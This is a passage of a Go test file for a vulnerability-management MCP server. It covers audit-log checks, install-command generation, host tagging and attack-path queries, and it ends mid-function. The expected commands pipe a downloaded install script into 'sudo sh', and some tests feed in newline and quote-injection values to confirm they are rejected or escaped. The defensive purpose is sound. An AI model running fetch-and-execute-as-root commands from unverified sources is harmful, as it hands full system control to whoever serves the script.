	if badHash == cpHash {
		badHash = strings.Repeat("1", 64)
	}
	result, text, isErr = callTool(t, s, reader, "verify_audit_log", map[string]any{
		"checkpoint": fmt.Sprintf("%d:%s", int64(cpSeq), badHash),
	})
	if isErr {
		t.Fatalf("verify_audit_log mismatched checkpoint error: %s", text)
	}
	if result["valid"] != false || result["status"] != models.AuditVerifyStatusTampered || result["checkpoint_verified"] != false {
		t.Fatalf("mismatched checkpoint result = %+v", result)
	}

	for _, args := range []map[string]any{
		{"checkpoint": "bogus"},
		{"checkpoint_seq": int64(cpSeq)},
		{"checkpoint_hash": cpHash},
		{"checkpoint": checkpointStr, "checkpoint_seq": int64(cpSeq), "checkpoint_hash": cpHash},
	} {
		_, text, isErr = callTool(t, s, reader, "verify_audit_log", args)
		if !isErr || !strings.Contains(text, "checkpoint") {
			t.Errorf("invalid checkpoint args %+v error = %q isError = %v", args, text, isErr)
		}
	}

	_, text, isErr = callTool(t, s, denied, "verify_audit_log", map[string]any{})
	if !isErr || text != "forbidden: missing permission logs:read" {
		t.Errorf("verify_audit_log denied error = %q isError = %v", text, isErr)
	}

	_, otherRaw, err := a.CreateAPIKey(ctx, "ws_other", "verify-other", []string{models.PermLogsRead}, nil)
	if err != nil {
		t.Fatalf("create other workspace key: %v", err)
	}
	otherResult, text, isErr := callTool(t, s, otherRaw, "verify_audit_log", map[string]any{"workspace": "ws_other"})
	if isErr {
		t.Fatalf("verify_audit_log other workspace error: %s", text)
	}
	if otherResult["workspace_id"] != "ws_other" || otherResult["valid"] != true || otherResult["head_seq"].(float64) != 0 || otherResult["verified_count"].(float64) != 0 {
		t.Fatalf("other workspace verify = %+v", otherResult)
	}
	otherCP := asMap(t, otherResult["checkpoint"])
	if otherCP["seq"].(float64) != 0 {
		t.Fatalf("other workspace checkpoint = %+v", otherCP)
	}
}

func getPromptText(t *testing.T, s *Server, token, name string, args map[string]string) string {
	t.Helper()
	rec := rpc(t, s, token, "prompts/get", map[string]any{"name": name, "arguments": args})
	env := decodeEnvelope(t, rec)
	if env.Error != nil {
		t.Fatalf("prompts/get %s error: %+v", name, env.Error)
	}
	var out struct {
		Description string `json:"description"`
		Messages    []struct {
			Role    string `json:"role"`
			Content struct {
				Type string `json:"type"`
				Text string `json:"text"`
			} `json:"content"`
		} `json:"messages"`
	}
	if err := json.Unmarshal(env.Result, &out); err != nil {
		t.Fatalf("decode prompts/get %s: %v", name, err)
	}
	if out.Description == "" {
		t.Errorf("prompt %s has empty description", name)
	}
	if len(out.Messages) != 1 {
		t.Fatalf("prompt %s messages = %d, want 1", name, len(out.Messages))
	}
	if out.Messages[0].Role != "user" || out.Messages[0].Content.Type != "text" {
		t.Fatalf("prompt %s message = %+v", name, out.Messages[0])
	}
	return out.Messages[0].Content.Text
}

func TestMCPPrompts(t *testing.T) {
	t.Parallel()
	s, _, a := newTestServer(t)
	token := createKey(t, a, "read", auth.ScopeRead)

	rec := rpc(t, s, token, "prompts/list", nil)
	env := decodeEnvelope(t, rec)
	if env.Error != nil {
		t.Fatalf("prompts/list error: %+v", env.Error)
	}
	var listing struct {
		Prompts []struct {
			Name        string `json:"name"`
			Description string `json:"description"`
			Arguments   []struct {
				Name        string `json:"name"`
				Description string `json:"description"`
				Required    bool   `json:"required"`
			} `json:"arguments"`
		} `json:"prompts"`
	}
	if err := json.Unmarshal(env.Result, &listing); err != nil {
		t.Fatalf("decode prompts/list: %v", err)
	}
	want := map[string]int{
		"onboard_workspace":        1,
		"add_server":               4,
		"setup_alerts_and_wakeups": 1,
		"triage_fleet":             2,
	}
	if len(listing.Prompts) != len(want) {
		t.Fatalf("prompt count = %d, want %d", len(listing.Prompts), len(want))
	}
	for _, prompt := range listing.Prompts {
		count, ok := want[prompt.Name]
		if !ok {
			t.Errorf("unexpected prompt %q", prompt.Name)
			continue
		}
		if prompt.Description == "" {
			t.Errorf("prompt %q has empty description", prompt.Name)
		}
		if len(prompt.Arguments) != count {
			t.Errorf("prompt %q argument count = %d, want %d", prompt.Name, len(prompt.Arguments), count)
		}
		for _, argument := range prompt.Arguments {
			if argument.Name == "" || argument.Description == "" {
				t.Errorf("prompt %q argument = %+v", prompt.Name, argument)
			}
		}
		delete(want, prompt.Name)
	}
	if len(want) != 0 {
		t.Errorf("missing prompts: %v", want)
	}

	onboard := getPromptText(t, s, token, "onboard_workspace", map[string]string{"workspace": "ws_demo"})
	for _, needle := range []string{
		"Workspace: ws_demo",
		"Operator Workstation",
		"Server Host",
		"Remote Linux Hosts",
		"immediate value", "get_fleet_overview", "list_hosts",
		"awaiting", "batch setup preferences", "one or two compact turns",
		"standard", "fedramp_moderate", "fedramp_high", "stig",
		"fapolicyd_policy", "off", "auto", "required",
		"--enable-logs", "--enable-ebpf", "--canary-path",
		"env", "role", "region", "owner", "tier",
		"upsert_alert_channel", "upsert_wakeup", "repeat_mode", "once",
		"default_alert_severity", "critical", "high", "medium", "low",
		"Optional server-host configuration note", "log_store.retention_days", "VULNFROG_LOG_RETENTION_DAYS", "--log-retention-days",
		"Read-only safety", "forbidden", "vulnfrog policy set", "vulnfrog enroll command",
		"Fleet Operator", "keys:manage", "Authorize selected", "vulnfrog server key create",
		"get_agent_install_command", "approve_pairing", "list_pending_pairings",
		"get_compliance_summary", "get_crypto_posture",
	} {
		if !strings.Contains(onboard, needle) {
			t.Errorf("onboard_workspace prompt missing %q", needle)
		}
	}
	for _, needle := range []string{"Question 1", "Question 2", "Question 3", "Question 4", "Question 5", "Question 6", "Question 7", "one at a time"} {
		if strings.Contains(onboard, needle) {
			t.Errorf("onboard_workspace prompt still contains sequential interview marker %q", needle)
		}
	}

	addServer := getPromptText(t, s, token, "add_server", map[string]string{
		"hostname": "api-2", "tags": "env=prod,role=api", "enable_ebpf": "true", "enable_logs": "false",
	})
	for _, needle := range []string{
		"Remote Linux Host", "api-2", "env=prod,role=api",
		"Enable eBPF sensor: yes", "Enable security logs: no",
		"get_agent_install_command", "--tag", "/install.sh",
		"PAIR-XXXX", "list_pending_pairings", "approve_pairing",
		"list_hosts", "get_fleet_overview",
	} {
		if !strings.Contains(addServer, needle) {
			t.Errorf("add_server prompt missing %q", needle)
		}
	}

	alerts := getPromptText(t, s, token, "setup_alerts_and_wakeups", map[string]string{"workspace": "ws_demo"})
	for _, needle := range []string{
		"Workspace: ws_demo", "upsert_alert_channel", "upsert_wakeup",
		"openclaw", "hermes", "agent_webhook", "repeat_mode", "once",
		"include_mcp_token", "test_wakeup", "list_wakeups",
		"default_alert_severity", "critical", "high", "medium", "low",
		"kev_promoted", "epss_spike",
	} {
		if !strings.Contains(alerts, needle) {
			t.Errorf("setup_alerts_and_wakeups prompt missing %q", needle)
		}
	}

	triage := getPromptText(t, s, token, "triage_fleet", map[string]string{
		"tags": "env=prod", "cve_id": "CVE-2024-6387",
	})
	for _, needle := range []string{
		"env=prod", "CVE-2024-6387",
		"get_fleet_overview", "list_findings", "get_attack_surface", "assess_cve",
		"get_compliance_summary", "get_crypto_posture", "get_runtime_summary",
	} {
		if !strings.Contains(triage, needle) {
			t.Errorf("triage_fleet prompt missing %q", needle)
		}
	}

	rec = rpc(t, s, token, "prompts/get", map[string]any{"name": "does_not_exist"})
	env = decodeEnvelope(t, rec)
	if env.Error == nil || env.Error.Code != -32602 {
		t.Errorf("unknown prompt error = %+v, want code -32602", env.Error)
	}
	rec = rpc(t, s, token, "prompts/get", map[string]any{})
	env = decodeEnvelope(t, rec)
	if env.Error == nil || env.Error.Code != -32602 {
		t.Errorf("missing prompt name error = %+v, want code -32602", env.Error)
	}
}

func TestInstallCommandRejectsRemotePlaintextHTTP(t *testing.T) {
	t.Parallel()
	cases := []struct {
		baseURL string
		wantErr bool
	}{
		{baseURL: "http://remote.example.com", wantErr: true},
		{baseURL: "https://vulnfrog.test", wantErr: false},
		{baseURL: "http://127.0.0.1:8080", wantErr: false},
	}
	for _, tc := range cases {
		t.Run(tc.baseURL, func(t *testing.T) {
			st := testdb.OpenMemory(t, mcpTestTemplate, sqlite.Open)
			a := auth.NewLocalAdminAuth(st, "test-session-secret", false)
			s := NewServer(Options{Store: st, Auth: a, BaseURL: tc.baseURL})
			token := createKey(t, a, "writer", auth.ScopeRead, auth.ScopeWrite)

			for _, tool := range []string{"get_agent_install_command", "create_enrollment_token"} {
				_, text, isErr := callTool(t, s, token, tool, map[string]any{"label": "host"})
				if isErr != tc.wantErr {
					t.Fatalf("%s error = %v (%s), want error=%v", tool, isErr, text, tc.wantErr)
				}
				if tc.wantErr && !strings.Contains(text, "plaintext HTTP") {
					t.Errorf("%s error = %q, want plaintext HTTP refusal", tool, text)
				}
			}
			tokens, err := st.ListEnrollmentTokens(context.Background(), models.DefaultWorkspaceID)
			if err != nil {
				t.Fatalf("list enrollment tokens: %v", err)
			}
			if tc.wantErr && len(tokens) != 0 {
				t.Fatalf("rejected requests created %d enrollment token(s)", len(tokens))
			}
		})
	}
}

func TestGetAgentInstallCommand(t *testing.T) {
	t.Parallel()
	ls, err := logstore.NewParquetStore(t.TempDir())
	if err != nil {
		t.Fatalf("open parquet log store: %v", err)
	}
	t.Cleanup(func() {
		_ = ls.Close()
	})

	s, st, a := newTestServerWithLogStore(t, ls)
	writer := createKey(t, a, "writer", auth.ScopeRead, auth.ScopeWrite)

	result, text, isErr := callTool(t, s, writer, "get_agent_install_command", map[string]any{
		"enable_logs":  true,
		"enable_ebpf":  true,
		"canary_paths": []string{"/etc/vulnfrog/canary creds.txt", "/tmp/it's-canary"},
		"fim_paths":    []string{"/etc/app conf"},
		"tags":         map[string]string{"env": "prod", "role": "api", "region": ""},
	})
	if isErr {
		t.Fatalf("get_agent_install_command pair error: %s", text)
	}
	if result["mode"] != "pair" {
		t.Errorf("mode = %v, want pair", result["mode"])
	}
	if result["server_url"] != "https://vulnfrog.test" {
		t.Errorf("server_url = %v", result["server_url"])
	}
	wantCommand := `curl -fsSL --proto '=https' --proto-redir '=https' 'https://vulnfrog.test/install.sh' | sudo sh -s -- --pair --workspace 'ws_default' --enable-logs --enable-ebpf --tag 'env=prod' --tag 'region' --tag 'role=api' --fim-path '/etc/app conf' --canary-path '/etc/vulnfrog/canary creds.txt' --canary-path '/tmp/it'\''s-canary'`
	if result["install_command"] != wantCommand {
		t.Errorf("install_command = %q\nwant %q", result["install_command"], wantCommand)
	}
	if tags := asMap(t, result["tags"]); tags["env"] != "prod" || tags["role"] != "api" {
		t.Errorf("tags = %+v", tags)
	}
	if steps := asStrings(t, result["next_steps"]); len(steps) == 0 {
		t.Error("next_steps is empty")
	}

	_, text, isErr = callTool(t, s, writer, "get_agent_install_command", map[string]any{
		"canary_paths": []string{"bad\npath"},
	})
	if !isErr || !strings.Contains(text, "--canary-path must not contain newlines") {
		t.Errorf("newline canary path error = %q isError = %v", text, isErr)
	}
	_, text, isErr = callTool(t, s, writer, "get_agent_install_command", map[string]any{
		"fim_paths": []string{"   "},
	})
	if !isErr || !strings.Contains(text, "--fim-path must not be empty") {
		t.Errorf("empty fim path error = %q isError = %v", text, isErr)
	}
	_, text, isErr = callTool(t, s, writer, "get_agent_install_command", map[string]any{
		"tags": map[string]string{"bad key": "v"},
	})
	if !isErr {
		t.Errorf("invalid tags accepted: %s", text)
	}

	result, text, isErr = callTool(t, s, writer, "get_agent_install_command", map[string]any{
		"use_enroll_token": true,
		"label":            "vps-1",
		"enable_ebpf":      true,
	})
	if isErr {
		t.Fatalf("get_agent_install_command token error: %s", text)
	}
	if result["mode"] != "enroll_token" {
		t.Errorf("mode = %v, want enroll_token", result["mode"])
	}
	rawToken, _ := result["raw_token"].(string)
	if !strings.HasPrefix(rawToken, "vfe_") {
		t.Errorf("raw_token = %q, want vfe_ prefix", rawToken)
	}
	tokenView := asMap(t, result["token"])
	if tokenView["label"] != "vps-1" {
		t.Errorf("token label = %v, want vps-1", tokenView["label"])
	}
	wantTokenCommand := `export VULNFROG_ENROLL_TOKEN='` + rawToken + `' && curl -fsSL --proto '=https' --proto-redir '=https' 'https://vulnfrog.test/install.sh' | sudo --preserve-env=VULNFROG_ENROLL_TOKEN sh -s -- --enable-ebpf`
	if result["install_command"] != wantTokenCommand {
		t.Errorf("token install_command = %q\nwant %q", result["install_command"], wantTokenCommand)
	}
	tokens, err := st.ListEnrollmentTokens(context.Background(), models.DefaultWorkspaceID)
	if err != nil {
		t.Fatalf("list enrollment tokens: %v", err)
	}
	if len(tokens) != 1 || tokens[0].Label != "vps-1" {
		t.Fatalf("stored enrollment tokens = %+v", tokens)
	}

	result, text, isErr = callTool(t, s, writer, "get_agent_install_command", map[string]any{
		"use_enroll_token": true,
		"label":            "no-flags",
	})
	if isErr {
		t.Fatalf("get_agent_install_command no-flag token error: %s", text)
	}
	noFlagCommand, _ := result["install_command"].(string)
	if !strings.HasSuffix(noFlagCommand, " sh") || strings.Contains(noFlagCommand, " -s -- ") {
		t.Errorf("no-flag token command = %q", noFlagCommand)
	}
	_, text, isErr = callTool(t, s, writer, "get_agent_install_command", map[string]any{
		"use_enroll_token": true,
		"ttl_minutes":      10081,
	})
	if !isErr || !strings.Contains(text, "must not exceed") {
		t.Errorf("oversized ttl error = %q isError = %v", text, isErr)
	}

	reader := createKey(t, a, "audit-reader", models.PermLogsRead)
	audit, text, isErr := callTool(t, s, reader, "query_audit_log", map[string]any{"action": "enrollment_token.create"})
	if isErr {
		t.Fatalf("query_audit_log error: %s", text)
	}
	if audit["total"] != float64(2) {
		t.Errorf("enrollment_token.create audit total = %v, want 2", audit["total"])
	}
	for _, raw := range asSlice(t, audit["events"]) {
		fields := asMap(t, asMap(t, raw)["fields"])
		if fields["resource_type"] != "enrollment_token" || fields["resource_id"] == "" {
			t.Errorf("audit fields = %+v", fields)
		}
	}

	readOnly := createKey(t, a, "read-only", auth.ScopeRead)
	_, text, isErr = callTool(t, s, readOnly, "get_agent_install_command", map[string]any{})
	if !isErr || text != "forbidden: missing permission hosts:enroll" {
		t.Errorf("read-only error = %q isError = %v", text, isErr)
	}
}

func TestSetHostTags(t *testing.T) {
	t.Parallel()
	ls, err := logstore.NewParquetStore(t.TempDir())
	if err != nil {
		t.Fatalf("open parquet log store: %v", err)
	}
	t.Cleanup(func() {
		_ = ls.Close()
	})

	s, st, a := newTestServerWithLogStore(t, ls)
	host, _ := seedHost(t, st)
	writer := createKey(t, a, "writer", auth.ScopeRead, auth.ScopeWrite)

	result, text, isErr := callTool(t, s, writer, "set_host_tags", map[string]any{
		"host_id": host.ID,
		"set":     map[string]string{"env": "prod", "role": "web"},
	})
	if isErr {
		t.Fatalf("set_host_tags set error: %s", text)
	}
	if result["host_id"] != host.ID {
		t.Errorf("host_id = %v, want %s", result["host_id"], host.ID)
	}
	tags := asMap(t, result["tags"])
	if tags["env"] != "prod" || tags["role"] != "web" {
		t.Errorf("tags after set = %+v", tags)
	}

	result, text, isErr = callTool(t, s, writer, "set_host_tags", map[string]any{
		"host_id": host.ID,
		"set":     map[string]string{"tier": "web"},
		"unset":   []string{"role"},
	})
	if isErr {
		t.Fatalf("set_host_tags unset error: %s", text)
	}
	tags = asMap(t, result["tags"])
	if tags["env"] != "prod" || tags["tier"] != "web" {
		t.Errorf("tags after unset = %+v", tags)
	}
	if _, ok := tags["role"]; ok {
		t.Errorf("role tag was not removed: %+v", tags)
	}

	result, text, isErr = callTool(t, s, writer, "set_host_tags", map[string]any{
		"host_id": host.ID,
		"tags":    map[string]string{"owner": "sec"},
	})
	if isErr {
		t.Fatalf("set_host_tags replace error: %s", text)
	}
	tags = asMap(t, result["tags"])
	if len(tags) != 1 || tags["owner"] != "sec" {
		t.Errorf("tags after replace = %+v", tags)
	}

	_, text, isErr = callTool(t, s, writer, "set_host_tags", map[string]any{
		"host_id": host.ID,
		"tags":    map[string]string{"a": "b"},
		"set":     map[string]string{"c": "d"},
	})
	if !isErr || text != "specify either tags (replace) or set/unset (patch), not both" {
		t.Errorf("conflict error = %q isError = %v", text, isErr)
	}
	_, text, isErr = callTool(t, s, writer, "set_host_tags", map[string]any{"host_id": host.ID})
	if !isErr {
		t.Error("empty set_host_tags patch succeeded")
	}
	_, text, isErr = callTool(t, s, writer, "set_host_tags", map[string]any{"set": map[string]string{"a": "b"}})
	if !isErr || !strings.Contains(text, "host_id is required") {
		t.Errorf("missing host_id error = %q isError = %v", text, isErr)
	}
	_, text, isErr = callTool(t, s, writer, "set_host_tags", map[string]any{
		"host_id": host.ID,
		"tags":    map[string]string{"bad key": "v"},
	})
	if !isErr {
		t.Errorf("invalid replacement tag accepted: %s", text)
	}
	_, text, isErr = callTool(t, s, writer, "set_host_tags", map[string]any{
		"host_id": host.ID,
		"unset":   []string{"bad key"},
	})
	if !isErr {
		t.Errorf("invalid unset key accepted: %s", text)
	}
	_, text, isErr = callTool(t, s, writer, "set_host_tags", map[string]any{
		"host_id": "hst_missing",
		"tags":    map[string]string{"env": "prod"},
	})
	if !isErr || !strings.Contains(text, "not found") {
		t.Errorf("missing host error = %q isError = %v", text, isErr)
	}

	reader := createKey(t, a, "audit-reader", models.PermLogsRead)
	audit, text, isErr := callTool(t, s, reader, "query_audit_log", map[string]any{"action": "host.tags.update"})
	if isErr {
		t.Fatalf("query_audit_log error: %s", text)
	}
	if audit["total"] != float64(3) {
		t.Errorf("host.tags.update audit total = %v, want 3", audit["total"])
	}
	for _, raw := range asSlice(t, audit["events"]) {
		fields := asMap(t, asMap(t, raw)["fields"])
		if fields["resource_type"] != "host" || fields["resource_id"] != host.ID || fields["outcome"] != "success" {
			t.Errorf("audit fields = %+v", fields)
		}
	}

	readOnly := createKey(t, a, "read-only", auth.ScopeRead)
	_, text, isErr = callTool(t, s, readOnly, "set_host_tags", map[string]any{"host_id": host.ID, "tags": map[string]string{"env": "prod"}})
	if !isErr || text != "forbidden: missing permission hosts:enroll" {
		t.Errorf("read-only error = %q isError = %v", text, isErr)
	}
}

func TestTagFiltering(t *testing.T) {
	t.Parallel()
	s, st, a := newTestServer(t)
	ctx := context.Background()
	host, _ := seedHost(t, st)
	public := seedPublicHost(t, st)
	now := time.Now().UTC()

	if _, err := st.SetHostTags(ctx, models.DefaultWorkspaceID, host.ID, map[string]string{"env": "prod", "role": "web"}, now); err != nil {
		t.Fatalf("tag web host: %v", err)
	}
	if _, err := st.SetHostTags(ctx, models.DefaultWorkspaceID, public.ID, map[string]string{"env": "prod", "role": "db"}, now); err != nil {
		t.Fatalf("tag db host: %v", err)
	}
	token := createKey(t, a, "read", auth.ScopeRead)

	cases := []struct {
		name   string
		tool   string
		tags   map[string]string
		want   int
		wantID string
	}{
		{"all prod hosts", "list_hosts", map[string]string{"env": "prod"}, 2, ""},
		{"web role", "list_hosts", map[string]string{"role": "web"}, 1, host.ID},
		{"key only", "list_hosts", map[string]string{"env": ""}, 2, ""},
		{"no match", "list_hosts", map[string]string{"env": "stage"}, 0, ""},
		{"db role", "list_hosts", map[string]string{"env": "prod", "role": "db"}, 1, public.ID},
	}
	for _, tc := range cases {
		result, text, isErr := callTool(t, s, token, tc.tool, map[string]any{"tags": tc.tags})
		if isErr {
			t.Fatalf("%s %s error: %s", tc.name, tc.tool, text)
		}
		hosts := asSlice(t, result["hosts"])
		if len(hosts) != tc.want {
			t.Errorf("%s %s count = %d, want %d", tc.name, tc.tool, len(hosts), tc.want)
			continue
		}
		if tc.wantID != "" && asMap(t, hosts[0])["id"] != tc.wantID {
			t.Errorf("%s host id = %v, want %s", tc.name, asMap(t, hosts[0])["id"], tc.wantID)
		}
	}

	findingCases := []struct {
		name string
		tags map[string]string
		want int
	}{
		{"all prod", map[string]string{"env": "prod"}, 1},
		{"and match", map[string]string{"env": "prod", "role": "web"}, 1},
		{"and mismatch", map[string]string{"env": "prod", "role": "db"}, 0},
		{"db role", map[string]string{"role": "db"}, 0},
		{"key only", map[string]string{"env": ""}, 1},
		{"no match", map[string]string{"env": "stage"}, 0},
	}
	for _, tc := range findingCases {
		result, text, isErr := callTool(t, s, token, "list_findings", map[string]any{"tags": tc.tags})
		if isErr {
			t.Fatalf("list_findings %s error: %s", tc.name, text)
		}
		if findings := asSlice(t, result["findings"]); len(findings) != tc.want {
			t.Errorf("list_findings %s count = %d, want %d", tc.name, len(findings), tc.want)
		}
	}

	result, text, isErr := callTool(t, s, token, "get_fleet_overview", map[string]any{"tags": map[string]string{"role": "web"}})
	if isErr {
		t.Fatalf("get_fleet_overview error: %s", text)
	}
	if result["host_count"] != float64(1) || result["online_hosts"] != float64(1) {
		t.Errorf("overview hosts = %v/%v, want 1/1", result["host_count"], result["online_hosts"])
	}
	if result["posture_score"] != float64(host.PostureScore) {
		t.Errorf("overview posture_score = %v, want %d", result["posture_score"], host.PostureScore)
	}
	if counts := asMap(t, result["finding_counts"]); counts["critical"] != float64(1) {
		t.Errorf("overview finding_counts = %+v", counts)
	}
	if len(asSlice(t, result["top_toxic_findings"])) != 1 {
		t.Errorf("overview top_toxic_findings = %v", result["top_toxic_findings"])
	}
	if len(asSlice(t, result["recent_drift"])) != 1 {
		t.Errorf("overview recent_drift = %v, want 1", len(asSlice(t, result["recent_drift"])))
	}

	result, text, isErr = callTool(t, s, token, "get_fleet_overview", map[string]any{"tags": map[string]string{"role": "db"}})
	if isErr {
		t.Fatalf("get_fleet_overview db error: %s", text)
	}
	if result["host_count"] != float64(1) {
		t.Errorf("db overview host_count = %v, want 1", result["host_count"])
	}
	if hosts := asSlice(t, result["hosts"]); asMap(t, hosts[0])["id"] != public.ID {
		t.Errorf("db overview host = %v, want %s", asMap(t, hosts[0])["id"], public.ID)
	}
	if len(asSlice(t, result["recent_drift"])) != 0 {
		t.Errorf("db overview recent_drift = %v, want 0", result["recent_drift"])
	}
	if counts := asMap(t, result["finding_counts"]); counts["critical"] != float64(0) {
		t.Errorf("db overview finding_counts = %+v", counts)
	}

	cryptoCases := []struct {
		name string
		tags map[string]string
		want int
	}{
		{"web", map[string]string{"role": "web"}, 1},
		{"db", map[string]string{"role": "db"}, 1},
		{"prod", map[string]string{"env": "prod"}, 2},
		{"and match", map[string]string{"env": "prod", "role": "web"}, 1},
		{"key only", map[string]string{"env": ""}, 2},
		{"no match", map[string]string{"env": "stage"}, 0},
	}
	for _, tc := range cryptoCases {
		result, text, isErr := callTool(t, s, token, "get_crypto_posture", map[string]any{"tags": tc.tags})
		if isErr {
			t.Fatalf("get_crypto_posture %s error: %s", tc.name, text)
		}
		if hosts := asSlice(t, result["hosts"]); len(hosts) != tc.want {
			t.Errorf("get_crypto_posture %s count = %d, want %d", tc.name, len(hosts), tc.want)
		}
	}

	for _, tc := range cryptoCases {
		result, text, isErr := callTool(t, s, token, "get_compliance_summary", map[string]any{"tags": tc.tags})
		if isErr {
			t.Fatalf("get_compliance_summary %s error: %s", tc.name, text)
		}
		if result["total_hosts"] != float64(tc.want) {
			t.Errorf("get_compliance_summary %s total_hosts = %v, want %d", tc.name, result["total_hosts"], tc.want)
		}
	}

	for _, tool := range []string{"list_hosts", "list_findings", "get_fleet_overview", "get_compliance_summary", "get_crypto_posture"} {
		_, text, isErr := callTool(t, s, token, tool, map[string]any{"tags": map[string]string{"bad key": "v"}})
		if !isErr {
			t.Errorf("%s accepted an invalid tag filter: %s", tool, text)
		}
	}
}

func TestGetFleetOverviewAwaitingFirstSnapshot(t *testing.T) {
	t.Parallel()
	s, st, a := newTestServer(t)
	scanned, _ := seedHost(t, st)
	now := time.Now().UTC().Truncate(time.Second)
	unscanned := models.Host{
		ID: "hst_unscanned", WorkspaceID: models.DefaultWorkspaceID, Hostname: "pending-1",
		Status: models.HostStatusOnline, LastHeartbeatAt: now, CreatedAt: now,
	}
	if err := st.UpsertHost(context.Background(), unscanned); err != nil {
		t.Fatalf("seed unscanned host: %v", err)
	}

	token := createKey(t, a, "fleet-reader", models.PermHostsRead)
	result, text, isErr := callTool(t, s, token, "get_fleet_overview", map[string]any{})
	if isErr {
		t.Fatalf("get_fleet_overview error: %s", text)
	}
	if result["host_count"] != float64(2) {
		t.Errorf("host_count = %v, want 2", result["host_count"])
	}
	if result["awaiting_first_snapshot"] != float64(1) {
		t.Errorf("awaiting_first_snapshot = %v, want 1", result["awaiting_first_snapshot"])
	}
	if result["online_hosts"] != float64(1) {
		t.Errorf("online_hosts = %v, want 1", result["online_hosts"])
	}
	if result["offline_hosts"] != float64(0) {
		t.Errorf("offline_hosts = %v, want 0", result["offline_hosts"])
	}
	if result["posture_score"] != float64(scanned.PostureScore) {
		t.Errorf("posture_score = %v, want %d (unscanned host must not skew it)", result["posture_score"], scanned.PostureScore)
	}
	statuses := map[string]string{}
	for _, raw := range asSlice(t, result["hosts"]) {
		host := asMap(t, raw)
		statuses[host["id"].(string)] = host["status"].(string)
	}
	if statuses[unscanned.ID] != string(models.HostStatusAwaitingFirstSnapshot) {
		t.Errorf("unscanned host status = %q, want %q", statuses[unscanned.ID], models.HostStatusAwaitingFirstSnapshot)
	}
	if statuses[scanned.ID] != string(models.HostStatusOnline) {
		t.Errorf("scanned host status = %q, want %q", statuses[scanned.ID], models.HostStatusOnline)
	}
}

func seedGraphHost(t *testing.T, st store.Store, id, hostname string, tags map[string]string, public bool) models.Host {
	t.Helper()
	ctx := context.Background()
	now := time.Now().UTC().Truncate(time.Second)
	host := models.Host{
		ID: id, WorkspaceID: models.DefaultWorkspaceID, Hostname: hostname, Tags: tags,
		OS: "linux", Status: models.HostStatusOnline, LastHeartbeatAt: now, CreatedAt: now,
	}
	if err := st.UpsertHost(ctx, host); err != nil {
		t.Fatalf("seed graph host: %v", err)
	}
	ports := []models.ListeningSocket{}
	if public {
		ports = append(ports, models.ListeningSocket{
			Protocol: "tcp", BindAddress: "0.0.0.0", Port: 6379, Process: "redis-server", User: "redis", Public: true,
		})
	}
	snap := models.Snapshot{
		ID: "snap_" + id, WorkspaceID: models.DefaultWorkspaceID, HostID: id, CollectedAt: now,
		Facts: models.SnapshotFacts{
			Host:     models.HostMetadata{Hostname: hostname, OS: "linux"},
			Ports:    ports,
			Firewall: models.FirewallPosture{Backend: "ufw", Active: false, DefaultInbound: "allow"},
		},
	}
	if err := st.CreateSnapshot(ctx, snap); err != nil {
		t.Fatalf("seed graph snapshot: %v", err)
	}
	host.LatestSnapshotID = snap.ID
	host.LastSnapshotAt = &snap.CollectedAt
	if err := st.UpsertHost(ctx, host); err != nil {
		t.Fatalf("update graph host: %v", err)
	}
	return host
}

func seedGraphCVEFinding(t *testing.T, st store.Store, hostID, id string, severity models.Severity, cve string) {
	t.Helper()
	now := time.Now().UTC().Truncate(time.Second)
	if _, err := st.ReplaceHostFindings(context.Background(), models.DefaultWorkspaceID, hostID, []models.Finding{{
		ID: id, Fingerprint: id, RuleID: analyzer.RuleCVEPackage, Category: models.CategoryCVE,
		Severity: severity, Status: models.FindingStatusOpen, Title: "Vulnerable redis package",
		Description: "A public service runs a vulnerable package.", Remediation: "Upgrade the package and restart the service.",
		Service: "redis-server", Port: 6379, CVEIDs: []string{cve},
		Evidence: map[string]any{"exposed": true}, FirstSeenAt: now, LastSeenAt: now,
	}}, now); err != nil {
		t.Fatalf("seed graph finding: %v", err)
	}
}

func TestGetAttackPaths(t *testing.T) {
	t.Parallel()
	s, st, a := newTestServer(t)
	prod := seedGraphHost(t, st, "hst_path_prod", "prod-api", map[string]string{"env": "prod", "role": "api"}, true)
	dev := seedGraphHost(t, st, "hst_path_dev", "dev-worker", map[string]string{"env": "dev", "role": "worker"}, true)
	seedGraphCVEFinding(t, st, prod.ID, "fnd_path_prod", models.SeverityCritical, "CVE-2024-3094")
	seedGraphCVEFinding(t, st, dev.ID, "fnd_path_dev", models.SeverityHigh, "CVE-2024-9999")

	token := createKey(t, a, "findings-reader", models.PermFindingsRead)

	result, text, isErr := callTool(t, s, token, "get_attack_paths", map[string]any{})
	if isErr {
		t.Fatalf("get_attack_paths error: %s", text)
	}
	if result["total_hosts"] != float64(2) || result["total_paths"] != float64(2) {
		t.Fatalf("unfiltered response = %+v, want 2 hosts and 2 paths", result)
	}
	hostsSeen := map[string]bool{}
	for _, raw := range asSlice(t, result["paths"]) {
		hostsSeen[asMap(t, raw)["host_id"].(string)] = true
	}
	if !hostsSeen[prod.ID] || !hostsSeen[dev.ID] {
		t.Errorf("unfiltered paths hosts = %v, want both prod and dev", hostsSeen)
	}

	result, text, isErr = callTool(t, s, token, "get_attack_paths", map[string]any{"tags": map[string]string{"env": "prod"}})
	if isErr {
		t.Fatalf("get_attack_paths tags error: %s", text)
	}
	if result["total_hosts"] != float64(1) {
		t.Errorf("tag-filtered total_hosts = %v, want 1", result["total_hosts"])
	}
	for _, raw := range asSlice(t, result["paths"]) {
		if got := asMap(t, raw)["host_id"]; got != prod.ID {
			t.Errorf("tag-filtered path host = %v, want %s", got, prod.ID)
		}
	}

	for _, hostRef := range []string{prod.ID, "PROD-API"} {
		result, text, isErr = callTool(t, s, token, "get_attack_paths", map[string]any{"host_id": hostRef})
		if isErr {
			t.Fatalf("get_attack_paths host_id %q error: %s", hostRef, text)
		}
		paths := asSlice(t, result["paths"])
		if result["total_hosts"] != float64(1) || len(paths) != 1 {
			t.Fatalf("host_id %q response = %+v, want one host and one path", hostRef, result)
		}
		if got := asMap(t, paths[0])["host_id"]; got != prod.ID {
			t.Errorf("host_id %q path host = %v, want %s", hostRef, got, prod.ID)
		}
	}

	result, text, isErr = callTool(t, s, token, "get_attack_paths", map[string]any{"severity": "critical"})
	if isErr {
		t.Fatalf("get_attack_paths severity error: %s", text)
	}
	criticalPaths := asSlice(t, result["paths"])
	if len(criticalPaths) == 0 {
		t.Fatal("severity filter returned no critical paths")
	}
	for _, raw := range criticalPaths {
		path := asMap(t, raw)
		if path["severity"] != string(models.SeverityCritical) {
			t.Errorf("severity-filtered path severity = %v, want critical", path["severity"])
		}
		if path["host_id"] == dev.ID {
